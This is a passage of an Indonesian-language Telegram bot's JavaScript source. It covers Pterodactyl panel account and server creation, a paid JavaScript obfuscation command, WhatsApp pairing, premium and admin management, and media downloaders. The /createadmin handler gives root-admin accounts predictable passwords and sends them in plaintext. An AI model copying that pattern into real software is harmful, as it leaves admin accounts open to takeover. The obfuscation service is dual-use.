        "Content-Type": "application/json",
        Authorization: `Bearer ${plta}`,
      },
      body: JSON.stringify({
        name: name,
        description: "",
        user: user.id,
        egg: parseInt(egg),
        docker_image: "ghcr.io/parkervcp/yolks:nodejs_18",
        startup: spc,
        environment: {
          INST: "npm",
          USER_UPLOAD: "0",
          AUTO_UPDATE: "0",
          CMD_RUN: "npm start",
        },
        limits: {
          memory: memo,
          swap: 0,
          disk: disk,
          io: 500,
          cpu: cpu,
        },
        feature_limits: {
          databases: 5,
          backups: 5,
          allocations: 1,
        },
        deploy: {
          locations: [parseInt(loc)],
          dedicated_ip: false,
          port_range: [],
        },
      }),
    });
    const data2 = await response2.json();
    server = data2.attributes;
  } catch (error) {
    bot.sendMessage(chatId, `Error: ${error.message}`);
  }
  if (user && server) {
    bot.sendMessage(
      chatId,
      `Nih Data Panelnya😁
NAMA: ${username}
EMAIL: ${email}
ID: ${user.id}
MEMORY: ${server.limits.memory === 0 ? "Unlimited" : server.limits.memory} MB
DISK: ${server.limits.disk === 0 ? "Unlimited" : server.limits.disk} MB
CPU: ${server.limits.cpu}%`
    );
    if (akunlo) {
      bot.sendPhoto(u, akunlo, {
        caption: `Hai @${u}

PANEL DATA ANDA :
×͜× Login : ${domain}
×͜× Username : ${user.username}
×͜× Password : ${password} 
┏━━━━━━━⬣
RULES :
│• Jangan Ddos Server
│• Wajib tutup domain saat screenshot
│• Jngan bagikan domain ke siapapun
┗━━━━━━━━━━━━━━━━━━⬣
𝗖𝗥𝗘𝗔𝗧𝗘 𝗣𝗔𝗡𝗘𝗟 𝗕𝗬 𝗭𝗢𝗥𝗢`,
      });
      bot.sendMessage(
        chatId,
        "Data Panel Sudah Dikirim Bos Ku Bisa Di Cek Ya!!🔥"
      );
    }
  } else {
    bot.sendMessage(chatId, "Haduh..Gagal Bosku Sabar Ya, Kayaknya ada kesalahan😮‍💨.");
  }
});
//▰▰▰▰▰▰▰▰▰▰▰▰▰▰▰▰▰▰▰▰▰▰▰//
// createadmin
bot.onText(/\/createadmin (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  const senderId = msg.from.id;
    
    if (!isOwner(senderId)) {
        return bot.sendMessage(
            chatId,
            "🤬 *Akses Ditolak*\nAnda tidak memiliki izin untuk menggunakan command ini.",
            { parse_mode: "MarkdownV2" }
        );
  }
  const commandParams = match[1].split(",");
  const panelName = commandParams[0].trim();
  const telegramId = commandParams[1].trim();
  if (commandParams.length < 2) {
    bot.sendMessage(
      chatId,
      "Format Salah! Penggunaan: /createadmin namapanel,idtele"
    );
    return;
  }
  const password = panelName + "117";
  try {
    const response = await fetch(`${domain}/api/application/users`, {
      method: "POST",
      headers: {
        Accept: "application/json",
        "Content-Type": "application/json",
        Authorization: `Bearer ${plta}`,
      },
      body: JSON.stringify({
        email: `${panelName}@admin.ZORO`,
        username: panelName,
        first_name: panelName,
        last_name: "Memb",
        language: "en",
        root_admin: true,
        password: password,
      }),
    });
    const data = await response.json();
    if (data.errors) {
      bot.sendMessage(chatId, JSON.stringify(data.errors[0], null, 2));
      return;
    }
    const user = data.attributes;
    const userInfo = `
TYPE: user
➟ ID: ${user.id}
➟ USERNAME: ${user.username}
➟ EMAIL: ${user.email}
➟ NAME: ${user.first_name} ${user.last_name}
➟ LANGUAGE: ${user.language}
➟ ADMIN: ${user.root_admin}
➟ CREATED AT: ${user.created_at}
    `;
    bot.sendMessage(chatId, userInfo);
    bot.sendMessage(
      telegramId,
      `
┏━⬣❏「 INFO DATA ADMIN PANEL 」❏
│➥  Login : ${domain}
│➥  Username : ${user.username}
│➥  Password : ${password} 
┗━━━━━━━━━⬣
│ Rules : 
│• Jangan Curi Sc
│• Jangan Buka Panel Orang
│• Jangan Ddos Server
│• Kalo jualan sensor domainnya
│• Jangan Bagi² Panel Free!😡
┗━━━━━━━━━━━━━━━━━━⬣
ᴢᴏʀᴏ ʜᴇʀᴇ!
    `
    );
  } catch (error) {
    console.error(error);
    bot.sendMessage(
      chatId,
      "Terjadi kesalahan dalam pembuatan admin. Silakan coba lagi nanti."
    );
  }
});
  
//▰▰▰▰▰▰▰▰▰▰▰▰▰▰▰▰▰▰▰▰▰▰▰//
// listsrv
bot.onText(/\/listsrv/, async (msg) => {
     const chatId = msg.chat.id;
    const senderId = msg.from.id;

    // Cek apakah pengguna memiliki izin (hanya pemilik yang bisa menjalankan perintah ini)
    if (!isOwner(senderId)) {
        return bot.sendMessage(
            chatId,
            "🤬 *Akses Ditolak*\nAnda tidak memiliki izin untuk menggunakan command ini.",
            { parse_mode: "MarkdownV2" }
        );
  }
  let page = 1; // Mengubah penggunaan args[0] yang tidak didefinisikan sebelumnya
  try {
    let f = await fetch(`${domain}/api/application/servers?page=${page}`, {
      // Menggunakan backticks untuk string literal
      method: "GET",
      headers: {
        Accept: "application/json",
        "Content-Type": "application/json",
        Authorization: `Bearer ${plta}`,
      },
    });
    let res = await f.json();
    let servers = res.data;
    let messageText = "Daftar server aktif yang dimiliki:\n\n";
    for (let server of servers) {
      let s = server.attributes;

      let f3 = await fetch(
        `${domain}/api/client/servers/${s.uuid.split("-")[0]}/resources`,
        {
          method: "GET",
          headers: {
            Accept: "application/json",
            "Content-Type": "application/json",
            Authorization: `Bearer ${pltc}`,
          },
        }
      );
      let data = await f3.json();
      let status = data.attributes ? data.attributes.current_state : s.status;

      messageText += `ID Server: ${s.id}\n`;
      messageText += `Nama Server: ${s.name}\n`;
      messageText += `Status: ${status}\n\n`;
    }

    bot.sendMessage(chatId, messageText);
  } catch (error) {
    console.error(error);
    bot.sendMessage(chatId, "Terjadi kesalahan dalam memproses permintaan.");
  }
});


// case enc

bot.onText(/\/encjava/, async (msg) => {
    const chatId = msg.chat.id;
    const senderId = msg.from.id;
    const userId = msg.from.id.toString();
     
     if (shouldIgnoreMessage(msg)) return;
    // Cek Premium User
if (!premiumUsers.some(user => user.id === senderId && new Date(user.expiresAt) > new Date())) {
  return bot.sendPhoto(chatId, randomImage, {
    caption: `\`\`\`KAMU TIDAK MEMILIKI AKSES\`\`\`
( ! ) Silahkan AddPremium Sebelum Menggunakan EncJava
`,
    parse_mode: "MarkdownV2",
    reply_markup: {
      inline_keyboard: [
        [{ text: "𝘖𝘸𝘯𝘦𝘳", url: "https://t.me/ZORONOTDEV" }]
      ]
    }
  });
}

   
    if (!msg.reply_to_message || !msg.reply_to_message.document) {
        return bot.sendMessage(chatId, "🙈 *Error:* Balas file .js dengan `/encjava`!", { parse_mode: "MarkdownV2" });
    }

    const file = msg.reply_to_message.document;
    if (!file.file_name.endsWith(".js")) {
        return bot.sendMessage(chatId, "🙈 *Error:* Hanya file .js yang didukung!", { parse_mode: "MarkdownV2" });
    }

    const encryptedPath = path.join(__dirname, `ZORO-encrypted-${file.file_name}`);

    try {
        const progressMessage = await bot.sendMessage(chatId, "🔒 Memulai proses enkripsi...");

        await updateProgress(bot, chatId, progressMessage, 10, "Mengunduh File");

        // **Perbaikan pengambilan file dari Telegram**
        const fileData = await bot.getFile(file.file_id);
        const fileUrl = `https://api.telegram.org/file/bot${BOT_TOKEN}/${fileData.file_path}`;
        const response = await axios.get(fileUrl, { responseType: "arraybuffer" });
        let fileContent = response.data.toString("utf-8");

        await updateProgress(bot, chatId, progressMessage, 20, "Mengunduh Selesai");

        // Cek apakah file valid sebelum dienkripsi
        try {
            new Function(fileContent);
        } catch (syntaxError) {
            throw new Error(`Kode awal tidak valid: ${syntaxError.message}`);
        }

        await updateProgress(bot, chatId, progressMessage, 40, "Inisialisasi Enkripsi");

        // Proses enkripsi menggunakan Aphocalyps Chaos Core
        const obfuscated = await JsConfuser.obfuscate(fileContent, getAphocalypsObfuscationConfig());
        let obfuscatedCode = obfuscated.code || obfuscated;

        if (typeof obfuscatedCode !== "string") {
            throw new Error("Hasil obfuscation bukan string");
        }

        // Cek apakah hasil enkripsi valid
        try {
            new Function(obfuscatedCode);
        } catch (postObfuscationError) {
            throw new Error(`Hasil obfuscation tidak valid: ${postObfuscationError.message}`);
        }

        await updateProgress(bot, chatId, progressMessage, 80, "Finalisasi Enkripsi");

        await fs.promises.writeFile(encryptedPath, obfuscatedCode);

        // Kirim file hasil enkripsi
        await bot.sendDocument(chatId, encryptedPath, {
            caption: "🔥 *File terenkripsi (ZOROxx Chaos Core) siap!*\n_©ZOROxx ENC_",
            parse_mode: "MarkdownV2"
        });

        await updateProgress(bot, chatId, progressMessage, 100, "ZOROxx Chaos Core Selesai");

        // Hapus file setelah dikirim
        try {
            await fs.promises.access(encryptedPath);
            await fs.promises.unlink(encryptedPath);
        } catch (err) {
            console.error("Gagal menghapus file:", err.message);
        }
    } catch (error) {
        await bot.sendMessage(chatId, `🙈 *Kesalahan:* ${error.message || "Tidak diketahui"}\n_Coba lagi dengan kode Javascript yang valid!_`, { parse_mode: "MarkdownV2" });

        // Hapus file jika ada error
        try {
            await fs.promises.access(encryptedPath);
            await fs.promises.unlink(encryptedPath);
        } catch (err) {
            console.error("Gagal menghapus file:", err.message);
        }
    }
});


bot.onText(/\/reqpair (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  if (!adminUsers.includes(msg.from.id) && !isOwner(msg.from.id)) {
  return bot.sendMessage(
    chatId,
    "🤬 *Akses Ditolak*\nAnda tidak memiliki izin untuk menggunakan command ini.",
    { parse_mode: "MarkdownV2" }
  );
}
  const botNumber = match[1].replace(/[^0-9]/g, "");

  try {
    await connectToWhatsApp(botNumber, chatId);
  } catch (error) {
    console.error("Error in addbot:", error);
    bot.sendMessage(
      chatId,
      "Terjadi kesalahan saat menghubungkan ke WhatsApp. Silakan coba lagi."
    );
  }
});

const moment = require('moment');

bot.onText(/\/setjeda (\d+[smh])/, (msg, match) => { 
const chatId = msg.chat.id; 
const response = setCooldown(match[1]);

bot.sendMessage(chatId, response); });


bot.onText(/\/addprem(?:\s(.+))?/, (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  if (!isOwner(senderId) && !adminUsers.includes(senderId)) {
      return bot.sendMessage(chatId, "🙈 Et Dah lu Siapa ?... Emang Gw kenal?.");
  }

  if (!match[1]) {
      return bot.sendMessage(chatId, "🙈 Missing input. Please provide a user ID and duration. Example: /addprem 123456789 30d.");
  }

  const args = match[1].split(' ');
  if (args.length < 2) {
      return bot.sendMessage(chatId, "🙈 Missing input. Please specify a duration. Example: /addprem 123456789 30d.");
  }

  const userId = parseInt(args[0].replace(/[^0-9]/g, ''));
  const duration = args[1];
  
  if (!/^\d+$/.test(userId)) {
      return bot.sendMessage(chatId, "🙈 Invalid input. User ID must be a number. Example: /addprem 123456789 30d.");
  }
  
  if (!/^\d+[dhm]$/.test(duration)) {
      return bot.sendMessage(chatId, "🙈 Invalid duration format. Use numbers followed by d (days), h (hours), or m (minutes). Example: 30d.");
  }

  const now = moment();
  const expirationDate = moment().add(parseInt(duration), duration.slice(-1) === 'd' ? 'days' : duration.slice(-1) === 'h' ? 'hours' : 'minutes');

  if (!premiumUsers.find(user => user.id === userId)) {
      premiumUsers.push({ id: userId, expiresAt: expirationDate.toISOString() });
      savePremiumUsers();
      console.log(`${senderId} added ${userId} to premium until ${expirationDate.format('YYYY-MM-DD HH:mm:ss')}`);
      bot.sendMessage(chatId, `🔥 User ${userId} has been added to the premium list until ${expirationDate.format('YYYY-MM-DD HH:mm:ss')}.`);
  } else {
      const existingUser = premiumUsers.find(user => user.id === userId);
      existingUser.expiresAt = expirationDate.toISOString(); // Extend expiration
      savePremiumUsers();
      bot.sendMessage(chatId, `🔥 User ${userId} is already a premium user. Expiration extended until ${expirationDate.format('YYYY-MM-DD HH:mm:ss')}.`);
  }
});

bot.onText(/\/cekprem/, (msg) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;

  if (!isOwner(senderId) && !adminUsers.includes(senderId)) {
    return bot.sendMessage(chatId, "🙈 You are not authorized to view the prem list.");
  }

  if (premiumUsers.length === 0) {
    return bot.sendMessage(chatId, "📌 No premium users found.");
  }

  let message = "```L I S T - R E G I S T \n\n```";
  premiumUsers.forEach((user, index) => {
    const expiresAt = moment(user.expiresAt).format('YYYY-MM-DD HH:mm:ss');
    message += `${index + 1}. ID: \`${user.id}\`\n   Expiration: ${expiresAt}\n\n`;
  });

  bot.sendMessage(chatId, message, { parse_mode: "MarkdownV2" });
});
//=====================================
bot.onText(/\/addadmin(?:\s(.+))?/, (msg, match) => {
    const chatId = msg.chat.id;
    const senderId = msg.from.id
    
        if (!isOwner(senderId)) {
        return bot.sendMessage(
            chatId,
            "🤬 *Akses Ditolak*\nAnda tidak memiliki izin untuk menggunakan command ini.",
            { parse_mode: "MarkdownV2" }
        );
    }

    if (!match || !match[1]) {
        return bot.sendMessage(chatId, "🙈 Missing input. Please provide a user ID. Example: /addadmin 6843967527.");
    }

    const userId = parseInt(match[1].replace(/[^0-9]/g, ''));
    if (!/^\d+$/.test(userId)) {
        return bot.sendMessage(chatId, "🙈 Invalid input. Example: /addadmin 6843967527.");
    }

    if (!adminUsers.includes(userId)) {
        adminUsers.push(userId);
        saveAdminUsers();
        console.log(`${senderId} Added ${userId} To Admin`);
        bot.sendMessage(chatId, `🔥 User ${userId} has been added as an admin.`);
    } else {
        bot.sendMessage(chatId, `🙈 User ${userId} is already an admin.`);
    }
});

bot.onText(/\/delprem(?:\s(\d+))?/, (msg, match) => {
    const chatId = msg.chat.id;
    const senderId = msg.from.id;

    // Cek apakah pengguna adalah owner atau admin
    if (!isOwner(senderId) && !adminUsers.includes(senderId)) {
        return bot.sendMessage(chatId, "🙈 You are not authorized to remove prem users.");
    }

    if (!match[1]) {
        return bot.sendMessage(chatId, "🙈 Please provide a user ID. Example: /prem 123456789");
    }

    const userId = parseInt(match[1]);

    if (isNaN(userId)) {
        return bot.sendMessage(chatId, "🙈 Invalid input. User ID must be a number.");
    }

    // Cari index user dalam daftar premium
    const index = premiumUsers.findIndex(user => user.id === userId);
    if (index === -1) {
        return bot.sendMessage(chatId, `🙈 User ${userId} is not in the regis list.`);
    }

    // Hapus user dari daftar
    premiumUsers.splice(index, 1);
    savePremiumUsers();
    bot.sendMessage(chatId, `🔥 User ${userId} has been removed from the prem list.`);
});

bot.onText(/\/deladmin(?:\s(\d+))?/, (msg, match) => {
    const chatId = msg.chat.id;
    const senderId = msg.from.id;

    // Cek apakah pengguna memiliki izin (hanya pemilik yang bisa menjalankan perintah ini)
    if (!isOwner(senderId)) {
        return bot.sendMessage(
            chatId,
            "🤬 *Akses Ditolak*\nAnda tidak memiliki izin untuk menggunakan command ini.",
            { parse_mode: "MarkdownV2" }
        );
    }

    // Pengecekan input dari pengguna
    if (!match || !match[1]) {
        return bot.sendMessage(chatId, "🙈 Missing input. Please provide a user ID. Example: /deladmin 6843967527.");
    }

    const userId = parseInt(match[1].replace(/[^0-9]/g, ''));
    if (!/^\d+$/.test(userId)) {
        return bot.sendMessage(chatId, "🙈 Invalid input. Example: /deladmin 6843967527.");
    }

    // Cari dan hapus user dari adminUsers
    const adminIndex = adminUsers.indexOf(userId);
    if (adminIndex !== -1) {
        adminUsers.splice(adminIndex, 1);
        saveAdminUsers();
        console.log(`${senderId} Removed ${userId} From Admin`);
        bot.sendMessage(chatId, `🔥 User ${userId} has been removed from admin.`);
    } else {
        bot.sendMessage(chatId, `🙈 User ${userId} is not an admin.`);
    }
});

const API_SOURCES = [
  "https://api.siputzx.my.id",
  "https://api.fgmods.xyz",
  "https://api.agatz.xyz",
];

// ========== PLAY COMMAND ==========
bot.on("message", async (msg) => {
  const text = msg.text || "";
  const chatId = msg.chat.id;

  if (text.startsWith("play") || text.startsWith("/play")) {
    const query = text.replace(/^\/?play\s*/i, "").trim();
    const userId = msg.from.id;

    if (!query)
      return bot.sendMessage(chatId, `⸙ <b>Format:</b> play Judul Lagu`, {
        parse_mode: "HTML",
      });

    let results = null;
    for (const api of API_SOURCES) {
      try {
        const { data } = await axios.get(
          `${api}/api/s/spotify?query=${encodeURIComponent(query)}`,
          { timeout: 15000 }
        );
        if (data?.status && data?.data?.length) {
          results = data.data;
          break;
        }
      } catch {
        continue;
      }
    }

    if (!results)
      return bot.sendMessage(
        chatId,
        `❌ Tidak ditemukan hasil untuk: <b>${escapeHtml(query)}</b>`,
        { parse_mode: "HTML" }
      );

    trackCache.set(chatId, results);

    const keyboard = results.slice(0, 10).map((track, i) => [
      { text: `${i + 1}. ${track.title} — ${track.artist}`, callback_data: `dl_${i}` }
    ]);

    return bot.sendMessage(chatId, `❀ SELECT MUSIC`, {
      parse_mode: "HTML",
      reply_markup: { inline_keyboard: keyboard },
    });
  }
});
bot.on("callback_query", async (query) => {
  const chatId = query.message.chat.id;
  const data = query.data;
  if (!data.startsWith("dl_")) return;

  const index = Number(data.split("_")[1]);
  const list = trackCache.get(chatId);
  if (!list || !list[index])
    return bot.answerCallbackQuery(query.id, { text: "❌ Data tidak ditemukan" });

  const track = list[index];
  await bot.answerCallbackQuery(query.id, { text: `🎵 ${track.title}` });

  let mp3Link = null;
  for (const api of API_SOURCES) {
    try {
      const { data } = await axios.get(
        `${api}/api/d/spotify?url=${encodeURIComponent(track.track_url || track.url)}`,
        { timeout: 20000 }
      );

      mp3Link =
        data?.data?.mp3DownloadLink ||
        data?.data?.download ||
        data?.data?.mp3 ||
        null;

      if (mp3Link) break;
    } catch {
      continue;
    }
  }

  if (!mp3Link)
    return bot.sendMessage(chatId, `❌ Gagal mendapatkan link MP3`, { parse_mode: "HTML" });

  try {
    const fileResp = await axios.get(mp3Link, {
      responseType: "arraybuffer",
      timeout: 120000,
    });
    const mp3Buffer = Buffer.from(fileResp.data);

    await bot.sendAudio(chatId, mp3Buffer, {
      caption: `⎙ <b>${escapeHtml(track.title)}</b>\n⸙ <i>${escapeHtml(track.artist)}</i>`,
      title: track.title,
      performer: track.artist,
      parse_mode: "HTML",
      thumb: track.thumbnail || track.artwork_url || undefined,
    });

    await bot.deleteMessage(chatId, query.message.message_id).catch(() => {});
  } catch (err) {
    return bot.sendMessage(
      chatId,
      `⸙ <b>${escapeHtml(track.title)}</b>\n<a href="${mp3Link}">Klik untuk download</a>`,
      { parse_mode: "HTML" }
    );
  }
});


    const YTDL_PAGE = 10;

bot.onText(/^\/?ytdl(?:\s+(.+))?$/, async (msg, match) => {
  const chatId = msg.chat.id;
  const query = match[1];
  const senderId = msg.from.id;
const args = msg.text.split(' ').slice(1)

const url = args[0]?.trim()
  

  if (!query) {
    return bot.sendMessage(
      chatId,
      "Gunakan:\n/ytdl judul lagu",
      { parse_mode: "Markdown" }
    );
  }

  try {
    const res = await axios.get(
      `https://api.deline.web.id/search/youtube?q=${encodeURIComponent(query)}`
    );

    const results = res.data.result;
    if (!results.length) {
      return bot.sendMessage(chatId, "❌ Tidak ditemukan.");
    }

    global.ytdlCache ??= {};
    global.ytdlCache[chatId] = results;

    sendYtdlPage(chatId, 0);
  } catch (e) {
    bot.sendMessage(chatId, "❌ Error search YouTube.");
  }
});

function sendYtdlPage(chatId, page) {
  const data = global.ytdlCache[chatId];
  if (!data) return;

  const start = page * YTDL_PAGE;
  const end = start + YTDL_PAGE;
  const slice = data.slice(start, end);

  const keyboard = [];

  // ===== LIST LAGU (1 ROW = 1 BUTTON) =====
  slice.forEach((v, i) => {
    keyboard.push([
      {
        text: `${start + i + 1}. ${v.title.slice(0, 50)}`,
        callback_data: `ytdl_mp3|${v.link}`
      }
    ]);
  });

  // ===== NAV BUTTON (SEJAJAR) =====
  const nav = [];

  if (page > 0) {
    nav.push({
      text: "⬅ Back",
      callback_data: `ytdl_page|${page - 1}`
    });
  }

  if (end < data.length) {
    nav.push({
      text: "Next ➡",
      callback_data: `ytdl_page|${page + 1}`
    });
  }

  if (nav.length) keyboard.push(nav);

  bot.sendMessage(chatId, "🎧 *YouTube MP3 Downloader*\nPilih lagu:", {
    parse_mode: "Markdown",
    reply_markup: {
      inline_keyboard: keyboard
    }
  });
}


bot.on("callback_query", async (q) => {
  const chatId = q.message.chat.id;
  const data = q.data;

  // ===== PAGINATION =====
if (data.startsWith("ytdl_page")) {
  const page = Number(data.split("|")[1]);

  return bot.editMessageReplyMarkup(
    { inline_keyboard: [] },
    {
      chat_id: chatId,
      message_id: q.message.message_id
    }
  ).then(() => sendYtdlPage(chatId, page));
}

  // ===== AUTO MP3 DOWNLOAD =====
  if (data.startsWith("ytdl_mp3")) {
    const url = data.split("|")[1];

    await bot.answerCallbackQuery(q.id, {
      text: "⏳ Converting to MP3..."
    });

    await bot.editMessageText(
      "⏳ *Loading...*\nSedang convert ke MP3",
      {
        chat_id: chatId,
        message_id: q.message.message_id,
        parse_mode: "Markdown"
      }
    );

    try {
      const info = await axios.get(
      `https://qwerty-api.cloud/dl/yt?url=${encodeURIComponent(url)}`
      );

      const r = info.data.result;

      const stream = await axios({
        url: r.mp3,
        method: "GET",
        responseType: "stream",
        timeout: 0,
        maxContentLength: Infinity,
        maxBodyLength: Infinity
      });

      await bot.sendAudio(chatId, stream.data, {
        title: r.title,
        filename: `${r.title}.mp3`,
        caption: `🎧 *${r.title}*`,
        parse_mode: "Markdown"
      });

    } catch (error) {
   console.error(error);
  bot.sendMessage(chatId, "Terjadi kesalahan dalam memproses permintaan.");
  }
 }
});
      
bot.onText(/\/ytsmp3 (.+)/, async (msg, match) => {
  const chatId = msg.chat.id
  const text = match[1]

  try {
    await bot.sendMessage(chatId, '⏳ Mencari audio...')

    let url = text
    let title = 'YouTube Audio'

    if (!/^https?:\/\//i.test(text)) {
      const search = await yts(text)
      const video = search.videos?.[0]
      if (!video) throw 'Video tidak ditemukan'

      url = video.url
      title = video.title
    }

    const result = await savenowDownload(url, 'mp3')
    if (!result?.download_url) throw 'Gagal download'

    await bot.sendAudio(chatId, result.download_url, {
        title: title,
        filename: `${title}.mp3`,
        caption: `<blockquote> 🎧 *${title} #SANZOPEGANTENG*</blockquote>`,
        parse_mode: "HTML"
      });
      
  } catch (e) {
    console.error(e)
    bot.sendMessage(chatId, '❌ Gagal memproses audio')
  }
})

bot.onText(/\/ytsmp4 (.+)/, async (msg, match) => {
  const chatId = msg.chat.id
  const text = match[1]

  try {
    await bot.sendMessage(chatId, '⏳ Mencari video...')

    let url = text
    let thumb = ''
    let title = 'YouTube Media'

    if (!/^https?:\/\//i.test(text)) {
      const search = await yts(text)
      const video = search.videos?.[0]
      if (!video) throw 'Video tidak ditemukan'

      url = video.url
      title = video.title
      thumb = video.thumbnail
    }

    const result = await savenowDownload(url, '720')
    if (!result?.download_url) throw 'Gagal download'

    await bot.sendVideo(chatId, result.download_url, {
        
        caption: ` 🎧 ${result.title}
#SANZOPEGANTENG`
        
      });
  } catch (e) {
    console.error(e)
    bot.sendMessage(chatId, '❌ Gagal memproses video')
  }
})

const trackCache = new Map();

const tiktokCache = new Map();

bot.onText(/^\/tiktoksearch (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  const keyword = match[1].trim();
  
  
  if (!keyword) {
    return bot.sendMessage(
      chatId,
      "❌ Masukkan kata kunci!\nContoh: `/tiktoksearch zoro edit`",
      { parse_mode: "Markdown" }
    );
  }

  const loading = await bot.sendMessage(chatId, "⸙ SEARCHING VIDEO TIKTOK SABAR MEK");

  try {
    const searchUrl = `https://www.tikwm.com/api/feed/search?keywords=${encodeURIComponent(keyword)}&count=5`;
    const res = await axios.get(searchUrl, { timeout: 20000 });
    const data = res.data;

    const videos =
      data.data?.videos ||
      data.data?.list ||
      data.data?.aweme_list ||
      data.data ||
      [];

    if (!Array.isArray(videos) || videos.length === 0) {
      await bot.deleteMessage(chatId, loading.message_id).catch(() => {});
      return bot.sendMessage(chatId, "⚠️ Tidak ada hasil ditemukan untuk kata kunci tersebut.");
    }

    const topVideos = videos.slice(0, 5);

    const uniqueKey = Math.random().toString(36).substring(2, 10);
    tiktokCache.set(uniqueKey, topVideos);

    const keyboard = topVideos.map((v, i) => {
      const title = (v.title || "Tanpa Judul").slice(0, 35);
      return [
        { text: `${i + 1}. ${title}`, callback_data: `tiktok|${uniqueKey}|${i}` },
      ];
    });

    await bot.deleteMessage(chatId, loading.message_id).catch(() => {});
    await bot.sendMessage(
      chatId,
      `⸙ Ditemukan *${topVideos.length}* hasil untuk:\n\`${keyword}\`\nPilih salah satu video di bawah ini:`,
      {
        parse_mode: "Markdown",
        reply_markup: { inline_keyboard: keyboard },
      }
    );
  } catch (err) {
    console.error("❌ TikTok Search Error:", err.message);
    await bot.deleteMessage(chatId, loading.message_id).catch(() => {});
    bot.sendMessage(chatId, "⚠️ Gagal mengambil hasil pencarian TikTok.");
  }
});
bot.on("callback_query", async (query) => {
  const chatId = query.message.chat.id;
  const data = query.data;

  if (!data.startsWith("tiktok|")) return;

  await bot.answerCallbackQuery(query.id, { text: "⏳ MENGUNDUH VIDEO SABAR LOADING MEK" });

  const [, cacheKey, indexStr] = data.split("|");
  const index = parseInt(indexStr, 10);

  const cached = tiktokCache.get(cacheKey);
  if (!cached || !cached[index]) {
    return bot.sendMessage(chatId, "⚠️ Data video tidak ditemukan (cache kedaluwarsa).");
  }

  const v = cached[index];
  const author =
    v.author?.unique_id || v.author?.nickname || v.user?.unique_id || "unknown";
  const videoId = v.video_id || v.id || v.aweme_id || v.short_id || v.video?.id;
  const tiktokUrl = `https://www.tiktok.com/@${author}/video/${videoId}`;

  try {
    const res = await axios.post(
      "https://www.tikwm.com/api/",
      `url=${encodeURIComponent(tiktokUrl)}`,
      {
        headers: { "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8" },
        timeout: 30000,
      }
    );

    const result = res.data;
    if (!result || result.code !== 0 || !result.data) {
      throw new Error("Video tidak valid.");
    }

    const vid = result.data;
    const videoUrl = vid.play || vid.hdplay || vid.wmplay || vid.play_addr;

    const caption = `\`\`\`
☀ Zoro Searching\`\`\`
Video : *${vid.title || "Video TikTok"}*
Author : @${vid.author?.unique_id || "unknown"}
Likes : ${vid.digg_count || 0} 
Comment : ${vid.comment_count || 0}
[🌐 Lihat di TikTok](${tiktokUrl})`;

    await bot.sendVideo(chatId, videoUrl, {
      caption,
      parse_mode: "Markdown",
    });

  } catch (err) {
    console.error("❌ Gagal download:", err.message);
    bot.sendMessage(chatId, "⚠️ Gagal mengunduh video TikTok.");
  }
});

bot.onText(/\/cekidch (.+)/, async (msg, match) => {
    const chatId = msg.chat.id;
    const link = match[1];
    
    
    let result = await getWhatsAppChannelInfo(link);

    if (result.error) {
        bot.sendMessage(chatId, `🤬 ${result.error}`);
    } else {
        let teks = `
 *Informasi Channel WhatsApp*
 *ID:* ${result.id}
 *Nama:* ${result.name}
 *Total Pengikut:* ${result.subscribers}
 *Status:* ${result.status}
 *Verified:* ${result.verified}
        `;
        bot.sendMessage(chatId, teks);
    }
});
